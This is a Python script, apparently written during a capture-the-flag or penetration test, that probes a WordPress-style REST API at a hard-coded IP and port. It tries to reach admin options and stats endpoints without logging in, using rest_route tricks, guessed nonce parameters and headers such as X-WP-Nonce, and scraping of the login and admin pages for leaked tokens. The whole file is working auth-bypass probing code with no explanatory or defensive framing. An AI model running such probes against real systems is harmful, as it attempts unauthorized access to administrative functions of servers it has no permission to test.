# -*- coding: utf-8 -*-
"""WP-style auth surfaces: rest_route, nonce, _wpnonce, X-WP-Nonce, etc."""
import json, re, requests
B = "http://110.42.47.164:32092"
ADM = "/lp-json/lp/v2/admin/options"
STA = "/lp-json/lp/v2/admin/stats"
S = requests.Session(); S.headers.update({"Connection": "close"})

def show(tag, r):
    b = r.text
    if "rest_forbidden" in b: k = "403"
    elif "pong" in b: k = "PONG"
    elif "rest_no_route" in b: k = "404noroute"
    elif "parse_path_failed" in b: k = "400parse"
    elif "Fatal error" in b or "Warning" in b: k = "ERR:" + b[:120].replace("\n", " ")
    else: k = "OTHER(%d):%s" % (len(b), b[:80].replace("\n", " "))
    print("%-52s %s -> %s" % (tag, r.status_code, k))

print("=== 1. rest_route param")
for q in ["rest_route=/lp-json/lp/v2/admin/options",
          "rest_route=/lp-json/lp/v2/ping",
          "rest_route=/admin/options",
          "rest_route=/lp-json/lp/v2/admin/stats&secret=1"]:
    for base in ["/", "/index.php", "/lp-json/lp/v2"]:
        try:
            r = S.get(B + base + "?" + q, timeout=15)
            show("%s?%s" % (base, q), r)
        except Exception as e:
            print("%s?%s EXC %s" % (base, q, e))

print()
print("=== 2. nonce family params on admin/options")
for p in ["_wpnonce", "nonce", "wp_nonce", "_nonce", "_ajax_nonce", "rest_nonce", "_wpnonce_admin", "security"]:
    for v in ["1", "true", "admin"]:
        try:
            r = S.get(B + ADM + "?%s=%s" % (p, v), timeout=15)
            show("%s=%s" % (p, v), r)
        except Exception as e:
            print("%s EXC %s" % (p, e))

print()
print("=== 3. header nonce family")
for h in [{"X-WP-Nonce": "1"}, {"X-WP-Nonce": "true"}, {"X-WP-Nonce": "admin"},
          {"X-CSRF-Token": "1"}, {"X-Nonce": "1"}, {"X-WP-Admin": "1"},
          {"X-LP-Nonce": "1"}, {"X-Litepress-Nonce": "1"}]:
    try:
        r = S.get(B + ADM, headers=h, timeout=15)
        show(json.dumps(h), r)
    except Exception as e:
        print("%s EXC %s" % (h, e))

print()
print("=== 4. does login page leak nonce/token?")
r = S.get(B + "/login", timeout=15)
for pat in ["nonce", "token", "csrf", "secret", "hidden", "name=\"", "value=\""]:
    hits = re.findall(r".{0,60}%s.{0,60}" % pat, r.text, re.I)
    print("  %-10s %d hits" % (pat, len(hits)))
    for h in hits[:3]:
        print("     ...%s..." % h.replace("\n", " ")[:120])
print("  login page len", len(r.text))
print()
print("=== 5. admin page leak")
r = S.get(B + "/admin", timeout=15)
print("  /admin len", len(r.text))
print("  contains 'nonce':", "nonce" in r.text.lower())
print("  snippet:", re.sub(r"\s+", " ", r.text)[-500:])
